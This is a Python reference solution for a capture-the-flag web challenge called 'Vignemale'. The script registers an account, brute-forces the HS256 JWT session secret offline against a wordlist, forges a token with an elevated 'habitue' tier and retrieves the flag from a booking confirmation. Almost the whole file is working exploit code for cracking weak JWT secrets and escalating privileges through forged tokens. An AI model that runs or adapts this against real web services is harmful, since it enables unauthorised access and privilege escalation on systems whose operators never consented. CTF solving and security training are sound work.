#!/usr/bin/env python3
"""Reference solve for Web/Vignemale (stdlib only).

    ./solve.py http://<instance> /path/to/rockyou.txt

1. create a Randonneur account -> the session cookie is an HS256 JWT, payload tier=randonneur;
2. crack its secret offline against the wordlist (same as `hashcat -m 16500`);
3. re-sign the payload with tier=habitue and book a night -> the booking code is the flag.
"""
import base64
import hashlib
import hmac
import http.cookiejar
import json
import random
import re
import sys
import urllib.parse
import urllib.request

COOKIE = "vignemale_session"


def b64e(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64d(part: str) -> bytes:
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))


def crack(token: str, wordlist: str) -> bytes | None:
    h, p, s = token.split(".")
    msg, sig = f"{h}.{p}".encode(), b64d(s)
    with open(wordlist, "rb") as f:
        for line in f:
            key = line.rstrip(b"\r\n")
            if hmac.compare_digest(hmac.new(key, msg, hashlib.sha256).digest(), sig):
                return key
    return None


def main() -> int:
    base, wordlist = sys.argv[1].rstrip("/"), sys.argv[2]
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    user = f"solver{random.randrange(10**6)}"
    data = urllib.parse.urlencode({"username": user, "password": "solve-pw"}).encode()
    opener.open(f"{base}/inscription", data)
    token = next(c.value for c in jar if c.name == COOKIE)
    print("[*] token:", token)
    print("[*] payload:", b64d(token.split(".")[1]).decode())

    secret = crack(token, wordlist)
    if secret is None:
        print("[-] secret not in wordlist")
        return 1
    print("[+] secret:", secret.decode("latin-1"))

    h = b64e(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    p = b64e(json.dumps({"sub": user, "tier": "habitue"}).encode())
    forged = f"{h}.{p}.{b64e(hmac.new(secret, f'{h}.{p}'.encode(), hashlib.sha256).digest())}"

    req = urllib.request.Request(
        f"{base}/reservation",
        urllib.parse.urlencode({"arrivee": "2027-07-14", "nuits": "1", "personnes": "2"}).encode(),
        headers={"Cookie": f"{COOKIE}={forged}"},
    )
    body = urllib.request.urlopen(req).read().decode()
    m = re.search(r"pyr-ctf\{[^}]+\}", body)
    if not m:
        print("[-] no flag in the booking confirmation")
        return 1
    print("[+] flag:", m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
